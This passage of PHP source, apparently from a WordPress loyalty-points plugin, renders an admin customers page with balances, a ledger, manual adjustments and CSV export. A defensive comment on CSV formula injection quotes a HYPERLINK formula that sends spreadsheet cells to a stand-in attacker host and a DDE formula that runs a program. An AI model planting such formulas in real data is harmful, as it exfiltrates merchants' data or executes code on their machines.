<?php

declare(strict_types=1);

namespace Australcode\Rewards\Admin;

use Australcode\Rewards\Domain\Wallet\Balance;
use Australcode\Rewards\Domain\Wallet\BalanceDirectory;
use Australcode\Rewards\Domain\Wallet\CustomerBlock;
use Australcode\Rewards\Domain\Wallet\LedgerReason;
use Australcode\Rewards\Domain\Wallet\Transaction;
use Australcode\Rewards\Domain\Wallet\TransactionType;
use Australcode\Rewards\Service\WalletService;

defined( 'ABSPATH' ) || exit;

/**
 * Customers management view. Two modes:
 *
 *  - List: every user with a points balance, highest first, paginated (read
 *    model over BalanceDirectory).
 *  - Detail (`?user=<id>`): one customer's balance + lifetime totals, a
 *    paginated ledger of their movements, and a manual points-adjustment form
 *    (admin-post, nonce + capability) that writes through the WalletService so
 *    the balance and ledger stay in sync.
 */
final class CustomersPage {

	use RendersPageHeader;
	use RendersFlash;

	public const ADJUST_ACTION = 'acrwd_adjust_points';
	public const NONCE         = 'acrwd_adjust_points';
	public const EXPORT_ACTION = 'acrwd_export_customers';
	public const EXPORT_NONCE  = 'acrwd_export_customers';

	/**
	 * Desbloquear es CORE (wp-auditor/A-32, DS-12): el bloqueo se aplica en el núcleo en todos los
	 * builds, así que salir de él no puede depender de Pro. Bloquear sigue siendo una herramienta
	 * Pro (CustomerAdminPro).
	 */
	public const UNBLOCK_ACTION = 'acrwd_unblock_customer';

	/** Shared notice transient prefix — the Pro tools (CustomerAdminPro) flash here too. */
	public const FLASH_PREFIX = 'acrwd_customers_notice_';

	/**
	 * @internal Render slots that CustomerAdminPro fills, so this page can emit the
	 * Pro columns without referencing a class the free build does not ship. They
	 * carry no stable contract for third parties — the argument list follows
	 * whatever the table needs — so they stay out of the Help catalogue:
	 *
	 *   acrwd_customers_tools · acrwd_customers_bulk_toolbar ·
	 *   acrwd_customers_head_check · acrwd_customers_head_actions ·
	 *   acrwd_customers_row_check · acrwd_customers_row_actions
	 *
	 * Se disparan SIEMPRE: esta página no consulta la licencia (wp-auditor/A-26, DS-12). Cada
	 * listener Pro decide si pinta algo; en el free no hay listener y la tabla queda de sólo lectura.
	 *
	 * HooksCatalogParityTest exempts exactly the names written above. Adding a slot
	 * without adding it here fails CI, which is the point.
	 */

	private const CAPABILITY   = 'manage_woocommerce';
	private const PAGE_SLUG    = 'acrwd-customers';
	private const PER_PAGE     = 20;
	private const EXPORT_CHUNK = 500;

	public function __construct(
		private readonly BalanceDirectory $directory,
		private readonly WalletService $wallet,
		private readonly CustomerBlock $blocks,
	) {
	}

	public function register(): void {
		add_action( 'admin_post_' . self::ADJUST_ACTION, array( $this, 'handle_adjust' ) );
		add_action( 'admin_post_' . self::EXPORT_ACTION, array( $this, 'handle_export' ) );
		add_action( 'admin_post_' . self::UNBLOCK_ACTION, array( $this, 'handle_unblock' ) );
	}

	/**
	 * Desbloquea a un cliente (wp-auditor/A-32). Un cliente bloqueado desde Pro quedaba bloqueado en
	 * silencio para siempre en el free o con la licencia caída: ni ganaba ni canjeaba, y no había
	 * badge ni acción. Nonce + capability, como el resto de la pantalla.
	 */
	public function handle_unblock(): void {
		$this->guard();
		check_admin_referer( self::UNBLOCK_ACTION );

		$user_id = isset( $_GET['user'] ) ? absint( wp_unslash( $_GET['user'] ) ) : 0;
		if ( $user_id > 0 ) {
			$this->blocks->set_blocked( $user_id, false );
			$this->flash( 'success', __( 'Customer unblocked.', 'australcode-points-rewards' ) );
		}
		$this->redirect_to_list();
	}

	private function unblock_url( int $user_id ): string {
		return wp_nonce_url(
			add_query_arg(
				array(
					'action' => self::UNBLOCK_ACTION,
					'user'   => $user_id,
				),
				admin_url( 'admin-post.php' )
			),
			self::UNBLOCK_ACTION
		);
	}

	public function render(): void {
		$user_id = $this->requested_user_id();
		if ( $user_id > 0 ) {
			$this->render_detail( $user_id );
			return;
		}
		$this->render_list();
	}

	/*
	 * --------------------------------------------------------------------------
	 * Manual adjustment (admin-post)
	 * --------------------------------------------------------------------------
	 */

	public function handle_adjust(): void {
		$this->guard();
		check_admin_referer( self::NONCE );

		$user_id = isset( $_POST['user_id'] ) ? (int) $_POST['user_id'] : 0;
		$points  = isset( $_POST['points'] ) ? (int) $_POST['points'] : 0;
		$reason  = sanitize_text_field( (string) wp_unslash( $_POST['reason'] ?? '' ) );

		if ( $user_id <= 0 || false === get_userdata( $user_id ) ) {
			$this->flash( 'error', __( 'Unknown customer.', 'australcode-points-rewards' ) );
			$this->redirect_to_list();
		}

		if ( 0 === $points ) {
			// El motivo viaja de vuelta. Es el campo que hace AUDITABLE un ajuste manual
			// de saldo, y un formulario que lo borra en cada rechazo enseña a dejarlo en
			// blanco — `wp-ui-auditor/A-12`.
			$this->flash(
				'error',
				__( 'Enter a non-zero amount to adjust.', 'australcode-points-rewards' ),
				array( 'reason' => $reason )
			);
			$this->redirect_to_detail( $user_id );
		}

		// dinero/D-17: un código que se traduce al mostrar. Antes, sin motivo, se guardaba
		// «Manual adjustment» traducido al idioma del ADMINISTRADOR, y el cliente lo leía así.
		$this->wallet->credit( $user_id, $points, TransactionType::Adjust, $reason, null, null, LedgerReason::MANUAL_ADJUSTMENT );

		/**
		 * Fires after a single manual points adjustment from the Customers screen.
		 * The Pro "points updated" email listens here; bulk and CSV-import adjustments
		 * deliberately do NOT fire it (no per-customer email on batch ops). No listener
		 * in the free build.
		 *
		 * @hook acrwd_points_adjusted action ( int $user_id, int $points )
		 *
		 * @param int $user_id Customer id.
		 * @param int $points  Signed points adjusted (positive added, negative removed).
		 */
		do_action( 'acrwd_points_adjusted', $user_id, $points );

		$this->flash(
			'success',
			sprintf(
				/* translators: %s: signed points amount, e.g. +100 or -50. */
				__( 'Adjusted balance by %s points.', 'australcode-points-rewards' ),
				$this->signed( $points )
			)
		);
		$this->redirect_to_detail( $user_id );
	}

	/*
	 * --------------------------------------------------------------------------
	 * Export (admin-post) — FREE. Streams every balance as CSV.
	 * --------------------------------------------------------------------------
	 */

	public function handle_export(): void {
		$this->guard();
		check_admin_referer( self::EXPORT_NONCE );

		$extra     = $this->export_extra_columns();
		$delimiter = $this->export_delimiter();

		nocache_headers();
		header( 'Content-Type: text/csv; charset=utf-8' );
		header( 'Content-Disposition: attachment; filename=' . $this->export_filename() );

		// phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_fopen -- streaming a download to the response body, not writing to the filesystem.
		$out = fopen( 'php://output', 'w' );
		if ( false === $out ) {
			exit;
		}

		// UTF-8 BOM so spreadsheet apps read accented names correctly.
		// phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_fwrite -- writing to the open output stream.
		fwrite( $out, "\xEF\xBB\xBF" );

		// phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_fputcsv -- writing CSV to the open output stream.
		fputcsv( $out, $this->export_header( $extra ), $delimiter );

		$offset = 0;
		do {
			$rows    = $this->directory->paginate( self::EXPORT_CHUNK, $offset );
			$count   = count( $rows );
			$blocked = array_flip( $this->blocks->blocked_among( $this->row_user_ids( $rows ) ) );

			foreach ( $rows as $balance ) {
				// phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_fputcsv -- writing CSV to the open output stream.
				fputcsv( $out, $this->export_line( $balance, isset( $blocked[ $balance->user_id ] ), $extra ), $delimiter );
			}

			$offset += self::EXPORT_CHUNK;
		} while ( self::EXPORT_CHUNK === $count );

		// phpcs:ignore WordPress.WP.AlternativeFunctions.file_system_operations_fclose -- closing the output stream.
		fclose( $out );
		exit;
	}

	/**
	 * Las columnas que otro código suma al export, entre «Lifetime redeemed» y «Blocked».
	 *
	 * 🔴 wp-auditor/A-26 (DS-12). La columna Tier salía de un `if ( $is_pro )` en este archivo, que
	 * viaja en el free: un check de licencia en el core. La aporta ahora el Pro (CustomerAdminPro) por
	 * este filtro, y decide él si hay licencia. En el free nadie lo escucha.
	 *
	 * @hook acrwd_customers_csv_columns filter ( array $columns )
	 *
	 * @return array<string,array{header:string,value:callable}> Clave => cabecera y un callable
	 *         `(Balance): string`. Las celdas se neutralizan con csv_safe().
	 */
	public function export_extra_columns(): array {
		/**
		 * Filters the extra columns of the Customers CSV export, placed after «Lifetime redeemed».
		 * Each entry is `array( 'header' => string, 'value' => callable( Balance $balance ): string )`;
		 * cells are formula-neutralised before writing. The Pro build adds «Tier» here. Added in 1.4.0.
		 *
		 * @param array<string,array{header:string,value:callable}> $columns Extra columns, keyed by id.
		 */
		$columns = apply_filters( 'acrwd_customers_csv_columns', array() );

		$out = array();
		foreach ( is_array( $columns ) ? $columns : array() as $key => $column ) {
			if ( is_array( $column ) && isset( $column['header'] ) && is_callable( $column['value'] ?? null ) ) {
				$out[ (string) $key ] = array(
					'header' => (string) $column['header'],
					'value'  => $column['value'],
				);
			}
		}
		return $out;
	}

	/**
	 * @param array<string,array{header:string,value:callable}> $extra
	 * @return string[]
	 */
	public function export_header( array $extra ): array {
		$headers = array(
			__( 'User ID', 'australcode-points-rewards' ),
			__( 'Name', 'australcode-points-rewards' ),
			__( 'Email', 'australcode-points-rewards' ),
			__( 'Balance', 'australcode-points-rewards' ),
			__( 'Lifetime earned', 'australcode-points-rewards' ),
			__( 'Lifetime redeemed', 'australcode-points-rewards' ),
		);
		foreach ( $extra as $column ) {
			$headers[] = $column['header'];
		}
		// «Blocked» es core (wp-auditor/A-32): el bloqueo se aplica en todos los builds.
		$headers[] = __( 'Blocked', 'australcode-points-rewards' );
		return $headers;
	}

	/**
	 * @param array<string,array{header:string,value:callable}> $extra
	 * @return string[]
	 */
	public function export_line( Balance $balance, bool $blocked, array $extra ): array {
		$user = get_userdata( $balance->user_id );
		$line = array(
			(string) $balance->user_id,
			self::csv_safe( false !== $user ? $user->display_name : '' ),
			self::csv_safe( false !== $user ? $user->user_email : '' ),
			(string) $balance->points_balance,
			(string) $balance->lifetime_earned,
			(string) $balance->lifetime_redeemed,
		);
		foreach ( $extra as $column ) {
			$valor  = call_user_func( $column['value'], $balance );
			$line[] = self::csv_safe( is_scalar( $valor ) ? (string) $valor : '' );
		}
		$line[] = $blocked ? '1' : '0';
		return $line;
	}

	/**
	 * `;` en una tienda en español, `,` en el resto (api/R-08, DS-22). Excel en es-CL usa `;` como
	 * separador de lista: con `,` abría el export entero en una sola columna. El import (Pro)
	 * autodetecta los dos.
	 */
	public function export_delimiter(): string {
		$locale = get_locale();
		return ( 'es' === $locale || str_starts_with( $locale, 'es_' ) ) ? ';' : ',';
	}

	private function export_filename(): string {
		return 'australcode-rewards-customers-' . gmdate( 'Y-m-d' ) . '.csv';
	}

	/**
	 * Neutraliza una celda que una planilla leería como fórmula.
	 *
	 * 🔴 QUÉ DEFECTO CIERRA. `display_name` lo escribe EL CLIENTE, en Mi cuenta →
	 * Detalles de la cuenta (campo `account_display_name` de WooCommerce, que pasa por
	 * `wc_clean()`: quita etiquetas y NO toca un `=` inicial). Un nombre que empieza con
	 * `=`, `+`, `-`, `@`, tab o retorno de carro es una fórmula para Excel, LibreOffice y
	 * Numbers, y se evalúa con los permisos del COMERCIANTE en cuanto abre el export.
	 * `=HYPERLINK("https://evil.tld/?x="&A1&B1,"Ver")` exfiltra la planilla; la variante
	 * DDE `=cmd|' /C calc'!A0` corre un programa en Excel. Registrarse en la tienda es
	 * todo lo que hace falta: no hace falta ninguna cuenta privilegiada.
	 *
	 * Se ANTEPONE un apóstrofo en vez de borrar el carácter: la planilla lo trata como
	 * texto literal y no lo muestra, así que el nombre se sigue leyendo igual. Borrarlo
	 * mutilaría nombres legítimos («-Ana»), y escapar sólo el `=` deja vivas las otras
	 * cinco cabeceras.
	 *
	 * Se aplica a las tres columnas de texto libre. Las numéricas no son vector, y el
	 * `1`/`0` de bloqueo tampoco.
	 */
	public static function csv_safe( string $value ): string {
		if ( '' === $value ) {
			return $value;
		}

		return ( 1 === preg_match( '/^[=+\-@\t\r]/', $value ) ) ? "'" . $value : $value;
	}

	/**
	 * @param Balance[] $rows
	 * @return int[]
	 */
	private function row_user_ids( array $rows ): array {
		return array_map( static fn ( Balance $balance ): int => $balance->user_id, $rows );
	}

	/*
	 * --------------------------------------------------------------------------
	 * Detail view
	 * --------------------------------------------------------------------------
	 */

	private function render_detail( int $user_id ): void {
		$user    = get_userdata( $user_id );
		$balance = $this->wallet->get_balance( $user_id );

		echo '<div class="wrap acds-root acrwd-page"><div class="acds-wrap">';

		$name = ( false !== $user && '' !== $user->display_name )
			? $user->display_name
			/* translators: %d: WordPress user id. */
			: sprintf( __( 'User #%d', 'australcode-points-rewards' ), $user_id );

		$this->render_page_header(
			$name,
			false !== $user ? $user->user_email : '',
			array( admin_url( 'admin.php?page=' . self::PAGE_SLUG ) => __( '← Back to customers', 'australcode-points-rewards' ) )
		);
		$this->render_flash();

		$this->render_balance_card( $balance );
		$this->render_adjust_form( $user_id );
		$this->render_ledger( $user_id );

		echo '</div></div>';
	}

	private function render_balance_card( Balance $balance ): void {
		echo '<div class="acrwd-kpi-grid">';
		$this->kpi( __( 'Balance', 'australcode-points-rewards' ), $balance->points_balance );
		$this->kpi( __( 'Lifetime earned', 'australcode-points-rewards' ), $balance->lifetime_earned, $this->lifetime_tooltip() );
		$this->kpi( __( 'Lifetime redeemed', 'australcode-points-rewards' ), $balance->lifetime_redeemed, $this->lifetime_tooltip() );
		echo '</div>';
	}

	private function kpi( string $label, int $value, ?string $tooltip = null ): void {
		echo '<div class="acds-kpi"><span class="acds-kpi__value">'
			. esc_html( number_format_i18n( $value ) )
			. '</span><span class="acds-kpi__label">' . esc_html( $label );
		if ( null !== $tooltip ) {
			printf(
				' <span class="acrwd-kpi-info dashicons dashicons-info-outline" tabindex="0" role="img" title="%1$s" aria-label="%1$s"></span>',
				esc_attr( $tooltip )
			);
		}
		echo '</span></div>';
	}

	/**
	 * Why this customer's lifetime totals do not reconcile with their balance:
	 * gross running totals (never reduced by refunds) seeded from any migrated
	 * program. Mirrors AdminMenu::lifetime_tooltip().
	 */
	private function lifetime_tooltip(): string {
		return __( 'Gross running total — never reduced by refunds, and includes points migrated from a previous loyalty program. It will exceed the live balance.', 'australcode-points-rewards' );
	}

	private function render_adjust_form( int $user_id ): void {
		echo '<div class="acds-surface"><div class="acds-surface__head"><h2 class="acds-surface__title">'
			. esc_html__( 'Adjust points', 'australcode-points-rewards' ) . '</h2></div><div class="acds-surface__body">';
		echo '<p class="acds-muted">' . esc_html__( 'Add or remove points manually. Use a negative amount to deduct. The change is recorded in the ledger.', 'australcode-points-rewards' ) . '</p>';
		// A balance below zero is intentional, not a bug to be tidied away: it is
		// what a refund after a redemption honestly leaves behind. Said here
		// because this screen is where an admin first meets a negative number and
		// is tempted to "fix" it with a manual adjustment.
		echo '<p class="acds-muted">' . esc_html__( 'A balance can go below zero — for example when an order is refunded after the customer had already spent the points it earned. That is intentional: the customer earns their way back up, and cannot redeem again until the balance is above zero.', 'australcode-points-rewards' ) . '</p>';

		echo '<form method="post" action="' . esc_url( admin_url( 'admin-post.php' ) ) . '">';
		wp_nonce_field( self::NONCE );
		echo '<input type="hidden" name="action" value="' . esc_attr( self::ADJUST_ACTION ) . '">';
		echo '<input type="hidden" name="user_id" value="' . esc_attr( (string) $user_id ) . '">';

		// Tras un rechazo: el foco baja al campo culpable —el aviso sale 354 px más
		// arriba y `activeElement` quedaba en BODY— y el campo declara con
		// `aria-describedby` cuál es el mensaje que lo explica. Sin flash de error las
		// dos cosas se omiten: robar el foco en una carga normal es peor que no moverlo.
		$rechazado = array() !== $this->flash_data;

		echo '<p><label for="acrwd-points">' . esc_html__( 'Points (use a negative number to deduct)', 'australcode-points-rewards' ) . '</label><br>';
		echo '<input type="number" step="1" id="acrwd-points" name="points" class="acds-input acrwd-input-num" value="0"';
		if ( $rechazado ) {
			echo ' autofocus aria-describedby="' . esc_attr( self::flash_notice_id() ) . '"';
		}
		echo ' required></p>';

		echo '<p><label for="acrwd-reason">' . esc_html__( 'Reason (optional)', 'australcode-points-rewards' ) . '</label><br>';
		echo '<input type="text" id="acrwd-reason" name="reason" class="acds-input" maxlength="180" value="'
			. esc_attr( (string) ( $this->flash_data['reason'] ?? '' ) ) . '" placeholder="'
			. esc_attr__( 'e.g. Goodwill gesture', 'australcode-points-rewards' ) . '"></p>';

		echo '<p><button type="submit" class="acds-btn acds-btn--primary">' . esc_html__( 'Apply adjustment', 'australcode-points-rewards' ) . '</button></p>';
		echo '</form></div></div>';
	}

	private function render_ledger( int $user_id ): void {
		$total = $this->wallet->count_transactions( $user_id );

		echo '<div class="acds-surface"><div class="acds-surface__head"><h2 class="acds-surface__title">'
			. esc_html__( 'History', 'australcode-points-rewards' ) . '</h2></div>';

		if ( 0 === $total ) {
			echo '<div class="acds-surface__body"><p class="acds-muted">' . esc_html__( 'No points activity yet.', 'australcode-points-rewards' ) . '</p></div></div>';
			return;
		}

		$pages   = (int) max( 1, (int) ceil( $total / self::PER_PAGE ) );
		$paged   = min( $this->current_page(), $pages );
		$offset  = ( $paged - 1 ) * self::PER_PAGE;
		$entries = $this->wallet->get_transactions( $user_id, self::PER_PAGE, $offset );

		echo '<table class="acds-tbl acds-table-cards"><thead><tr>';
		echo '<th>' . esc_html__( 'Date', 'australcode-points-rewards' ) . '</th>';
		echo '<th>' . esc_html__( 'Type', 'australcode-points-rewards' ) . '</th>';
		echo '<th>' . esc_html__( 'Points', 'australcode-points-rewards' ) . '</th>';
		echo '<th>' . esc_html__( 'Balance', 'australcode-points-rewards' ) . '</th>';
		echo '<th>' . esc_html__( 'Reason', 'australcode-points-rewards' ) . '</th>';
		echo '</tr></thead><tbody>';

		foreach ( $entries as $entry ) {
			$this->render_ledger_row( $entry );
		}

		echo '</tbody></table>';
		$this->render_pagination( $user_id, $paged, $pages );
		echo '</div>';
	}

	private function order_label( int $order_id ): string {
		/* translators: %d: order number. */
		$plantilla = __( 'Order #%d', 'australcode-points-rewards' );
		return sprintf( $plantilla, $order_id );
	}

	private function render_ledger_row( Transaction $entry ): void {
		$when = null !== $entry->created_at
			? (string) mysql2date( (string) get_option( 'date_format', 'Y-m-d' ), $entry->created_at )
			: '—';

		// dinero/D-17: el motivo se guarda como código y se TRADUCE al mostrar, con el número del
		// pedido (no su id interno). `LedgerReason::label()` respeta el texto libre de un ajuste.
		$reason = LedgerReason::label( $entry );
		if ( '' === $reason ) {
			$reason = null !== $entry->order_id ? $this->order_label( $entry->order_id ) : '—';
		}

		echo '<tr>';
		echo '<td data-label="' . esc_attr__( 'Date', 'australcode-points-rewards' ) . '">' . esc_html( $when ) . '</td>';
		echo '<td data-label="' . esc_attr__( 'Type', 'australcode-points-rewards' ) . '">' . esc_html( self::type_label( $entry->type ) ) . '</td>';
		echo '<td class="acds-cell-key" data-label="' . esc_attr__( 'Points', 'australcode-points-rewards' ) . '">' . esc_html( $this->signed( $entry->points_delta ) ) . '</td>';
		echo '<td data-label="' . esc_attr__( 'Balance', 'australcode-points-rewards' ) . '">' . esc_html( number_format_i18n( $entry->balance_after ) ) . '</td>';
		echo '<td data-label="' . esc_attr__( 'Reason', 'australcode-points-rewards' ) . '">' . esc_html( $reason ) . '</td>';
		echo '</tr>';
	}

	/*
	 * --------------------------------------------------------------------------
	 * List view
	 * --------------------------------------------------------------------------
	 */

	private function render_list(): void {
		$search  = $this->search_term();
		$has_any = $this->directory->count() > 0;

		echo '<div class="wrap acds-root acrwd-page"><div class="acds-wrap">';
		$this->render_page_header(
			__( 'Customers', 'australcode-points-rewards' ),
			__( 'Customers with a points balance and their accumulated activity.', 'australcode-points-rewards' ),
			$this->dashboard_back_action()
		);
		$this->render_flash();

		if ( ! $has_any && '' === $search ) {
			echo '<div class="acds-surface"><div class="acds-empty">';
			echo '<p class="acds-empty__title">' . esc_html__( 'No customers have earned points yet', 'australcode-points-rewards' ) . '</p>';
			echo '<p class="acds-empty__body">' . esc_html__( 'Once customers complete an order, their points balance appears here.', 'australcode-points-rewards' ) . '</p>';
			echo '<div class="acds-empty__cta"><a class="acds-btn acds-btn--primary" href="' . esc_url( admin_url( 'admin.php?page=acrwd-settings' ) ) . '">'
				. esc_html__( 'Review earning settings', 'australcode-points-rewards' ) . '</a></div>';
			echo '</div></div></div></div>';
			return;
		}

		$this->render_search_form( $search );

		$total = '' !== $search ? $this->directory->count_search( $search ) : $this->directory->count();

		if ( 0 === $total ) {
			echo '<div class="acds-surface"><div class="acds-empty">';
			echo '<p class="acds-empty__title">' . esc_html__( 'No customers match your search', 'australcode-points-rewards' ) . '</p>';
			echo '<p class="acds-empty__body">' . esc_html__( 'Try a different name, email or user ID.', 'australcode-points-rewards' ) . '</p>';
			echo '</div></div></div></div>';
			return;
		}

		$pages  = (int) max( 1, (int) ceil( $total / self::PER_PAGE ) );
		$paged  = min( $this->current_page(), $pages );
		$offset = ( $paged - 1 ) * self::PER_PAGE;
		$rows   = '' !== $search
			? $this->directory->search( $search, self::PER_PAGE, $offset )
			: $this->directory->paginate( self::PER_PAGE, $offset );

		$conteo = '' !== $search
			? sprintf(
				/* translators: %s: number of matching customers. */
				_n( '%s customer matches your search.', '%s customers match your search.', $total, 'australcode-points-rewards' ),
				number_format_i18n( $total )
			)
			: sprintf(
				/* translators: %s: number of customers. */
				_n( '%s customer with points.', '%s customers with points.', $total, 'australcode-points-rewards' ),
				number_format_i18n( $total )
			);

		// El bloqueo se ve en todos los builds (wp-auditor/A-32): se aplica en el núcleo.
		$blocked_ids = array_flip( $this->blocks->blocked_among( $this->row_user_ids( $rows ) ) );
		// Las herramientas de lote de Pro envuelven la tabla en un form; sin listener (el free) la
		// tabla queda de sólo lectura. Se mira si hay listener, no la licencia (wp-auditor/A-26).
		$bulk = false !== has_action( 'acrwd_customers_bulk_toolbar' );

		// Pro tools panel (CSV import) above the table. Rendered by CustomerAdminPro;
		// no listener in the free build.
		do_action( 'acrwd_customers_tools' );

		echo '<div class="acds-surface">';

		// EL CONTEO Y «Export CSV» CORONAN LA TABLA, no flotan sueltos encima. Antes vivían
		// en dos bandas horizontales distintas sin superficie que los contuviera —entre
		// buscador, conteo, botón y tabla había cuatro— en la pantalla más usada después
		// del Dashboard, y la única que no componía sus controles como sus vecinas
		// («Top earners», «Top movers»). `wp-ui-auditor/A-14`.
		//
		// El `__head` va ANTES de que el form de bulk de Pro abra: «Export CSV» es su
		// propio <form> con su propio nonce, y un <form> dentro de otro no es HTML válido
		// — el navegador descarta el interno y el botón deja de exportar.
		echo '<div class="acds-surface__head">';
		echo '<h2 class="acds-surface__title">' . esc_html( $conteo ) . '</h2>';
		$this->render_export_button();
		echo '</div>';

		// The Pro bulk tools wrap the table in a POST form so per-row checkboxes and
		// the toolbar's action submit together. No listener in the free build, so the
		// form/toolbar never render and the list stays a plain read-only table.
		if ( $bulk ) {
			echo '<form method="post" action="' . esc_url( admin_url( 'admin-post.php' ) ) . '" class="acrwd-customers-bulk-form">';
			do_action( 'acrwd_customers_bulk_toolbar' );
		}

		// H3 de la familia: entre 601 y 1000 px la tabla pide su ancho y se desplaza DENTRO de
		// `.acds-table-scroll` (sombra lateral y teclado), no dentro de la tarjeta entera.
		echo '<div class="acds-table-scroll" tabindex="0" role="region" aria-label="' . esc_attr__( 'Customers', 'australcode-points-rewards' ) . '">';
		echo '<table class="acds-tbl acds-table-cards acrwd-tbl-fixed"><thead><tr>';
		do_action( 'acrwd_customers_head_check' );
		// Las clases `acrwd-col-*` son el ancla de los anchos que `table-layout: fixed`
		// exige (FD-202). Por NOMBRE y no por `nth-child`: la tabla tiene 8 columnas en
		// Pro y 5 en free (checkbox, Tier y Actions las pinta CustomerAdminPro), así que
		// cualquier regla posicional le da a `Customer` el ancho del checkbox en el build free.
		echo '<th class="acrwd-col-customer">' . esc_html__( 'Customer', 'australcode-points-rewards' ) . '</th>';
		echo '<th class="acrwd-col-email">' . esc_html__( 'Email', 'australcode-points-rewards' ) . '</th>';
		echo '<th class="acrwd-col-num">' . esc_html__( 'Balance', 'australcode-points-rewards' ) . '</th>';
		echo '<th class="acrwd-col-num">' . esc_html__( 'Lifetime earned', 'australcode-points-rewards' ) . '</th>';
		echo '<th class="acrwd-col-num">' . esc_html__( 'Lifetime redeemed', 'australcode-points-rewards' ) . '</th>';
		// Tier y Actions son columnas Pro: las pinta CustomerAdminPro (wp-auditor/A-26).
		do_action( 'acrwd_customers_head_actions' );
		echo '</tr></thead><tbody>';

		foreach ( $rows as $balance ) {
			$this->render_row( $balance, isset( $blocked_ids[ $balance->user_id ] ) );
		}

		echo '</tbody></table></div>';
		$this->render_list_pagination( $paged, $pages );
		if ( $bulk ) {
			echo '</form>';
		}
		echo '</div></div></div>';
	}

	/**
	 * Export-to-CSV button (FREE). A tiny POST form so the download carries a nonce.
	 */
	private function render_export_button(): void {
		echo '<div class="acrwd-list-actions acrwd-list-actions--in-head">';
		echo '<form method="post" action="' . esc_url( admin_url( 'admin-post.php' ) ) . '" class="acrwd-export-form">';
		echo '<input type="hidden" name="action" value="' . esc_attr( self::EXPORT_ACTION ) . '" />';
		wp_nonce_field( self::EXPORT_NONCE );
		echo '<button type="submit" class="acds-btn acds-btn--secondary acds-btn--sm">'
			. esc_html__( 'Export CSV', 'australcode-points-rewards' ) . '</button>';
		echo '</form></div>';
	}

	private function render_row( Balance $balance, bool $is_blocked ): void {
		$user = get_userdata( $balance->user_id );

		$name = ( false !== $user && '' !== $user->display_name )
			? $user->display_name
			/* translators: %d: WordPress user id. */
			: sprintf( __( 'User #%d', 'australcode-points-rewards' ), $balance->user_id );
		$email = false !== $user ? $user->user_email : '—';

		// data-label feeds the mobile card-collapse (≤600px): each cell shows its
		// column name via CSS ::before, with Balance promoted as the key figure.
		echo '<tr>';
		do_action( 'acrwd_customers_row_check', $balance->user_id );
		echo '<td class="acrwd-col-customer" data-label="' . esc_attr__( 'Customer', 'australcode-points-rewards' ) . '"><a href="' . esc_url( $this->detail_url( $balance->user_id ) ) . '">' . esc_html( $name ) . '</a>';
		if ( $is_blocked ) {
			// wp-auditor/A-32: el badge y la salida del bloqueo, en todos los builds.
			echo ' <span class="acds-badge acds-badge--error">' . esc_html__( 'Blocked', 'australcode-points-rewards' ) . '</span>';
			echo ' <a class="acrwd-unblock" href="' . esc_url( $this->unblock_url( $balance->user_id ) ) . '">' . esc_html__( 'Unblock', 'australcode-points-rewards' ) . '</a>';
		}
		echo '</td>';
		echo '<td class="acrwd-col-email" data-label="' . esc_attr__( 'Email', 'australcode-points-rewards' ) . '">' . esc_html( $email ) . '</td>';
		echo '<td class="acds-cell-key acrwd-col-num" data-label="' . esc_attr__( 'Balance', 'australcode-points-rewards' ) . '">' . esc_html( number_format_i18n( $balance->points_balance ) ) . '</td>';
		echo '<td class="acrwd-col-num" data-label="' . esc_attr__( 'Lifetime earned', 'australcode-points-rewards' ) . '">' . esc_html( number_format_i18n( $balance->lifetime_earned ) ) . '</td>';
		echo '<td class="acrwd-col-num" data-label="' . esc_attr__( 'Lifetime redeemed', 'australcode-points-rewards' ) . '">' . esc_html( number_format_i18n( $balance->lifetime_redeemed ) ) . '</td>';
		do_action( 'acrwd_customers_row_actions', $balance->user_id, $is_blocked, $balance );
		echo '</tr>';
	}

	private function render_search_form( string $search ): void {
		echo '<form method="get" class="acrwd-search-form">';
		echo '<input type="hidden" name="page" value="' . esc_attr( self::PAGE_SLUG ) . '" />';
		echo '<p class="search-box">';
		echo '<label class="screen-reader-text" for="acrwd-customer-search">'
			. esc_html__( 'Search customers', 'australcode-points-rewards' ) . '</label>';
		echo '<input type="search" id="acrwd-customer-search" name="s" value="' . esc_attr( $search )
			. '" placeholder="' . esc_attr__( 'Name, email or user ID', 'australcode-points-rewards' ) . '" />';
		echo ' <button type="submit" class="acds-btn acds-btn--secondary">' . esc_html__( 'Search customers', 'australcode-points-rewards' ) . '</button>';
		if ( '' !== $search ) {
			echo ' <a class="acds-btn acds-btn--ghost" href="' . esc_url( admin_url( 'admin.php?page=' . self::PAGE_SLUG ) ) . '">'
				. esc_html__( 'Clear', 'australcode-points-rewards' ) . '</a>';
		}
		echo '</p></form>';
	}

	private function search_term(): string {
		// phpcs:ignore WordPress.Security.NonceVerification.Recommended -- read-only search param, no state change.
		return isset( $_GET['s'] ) ? sanitize_text_field( wp_unslash( (string) $_GET['s'] ) ) : '';
	}

	/*
	 * --------------------------------------------------------------------------
	 * Shared helpers
	 * --------------------------------------------------------------------------
	 */

	/**
	 * Human label for a ledger entry type.
	 */
	public static function type_label( TransactionType $type ): string {
		return match ( $type ) {
			TransactionType::Earn   => __( 'Earned', 'australcode-points-rewards' ),
			TransactionType::Redeem => __( 'Redeemed', 'australcode-points-rewards' ),
			TransactionType::Expire => __( 'Expired', 'australcode-points-rewards' ),
			TransactionType::Adjust => __( 'Adjustment', 'australcode-points-rewards' ),
			TransactionType::Refund => __( 'Refund', 'australcode-points-rewards' ),
		};
	}

	private function signed( int $points ): string {
		$formatted = number_format_i18n( abs( $points ) );
		return ( $points < 0 ? '−' : '+' ) . $formatted;
	}

	private function render_list_pagination( int $paged, int $pages ): void {
		$this->render_pagination_links( $paged, $pages, fn ( int $p ): string => $this->list_page_url( $p ) );
	}

	private function render_pagination( int $user_id, int $paged, int $pages ): void {
		$this->render_pagination_links(
			$paged,
			$pages,
			fn ( int $p ): string => $this->detail_url( $user_id, $p )
		);
	}

	/**
	 * @param callable(int):string $url_for
	 */
	private function render_pagination_links( int $paged, int $pages, callable $url_for ): void {
		if ( $pages <= 1 ) {
			return;
		}

		echo '<div class="acds-pagination">';
		echo '<span class="acds-pagination__pages">' . sprintf(
			/* translators: 1: current page number, 2: total pages. */
			esc_html__( 'Page %1$s of %2$s', 'australcode-points-rewards' ),
			esc_html( number_format_i18n( $paged ) ),
			esc_html( number_format_i18n( $pages ) )
		) . '</span>';
		echo '<span class="acds-button-row">';
		if ( $paged > 1 ) {
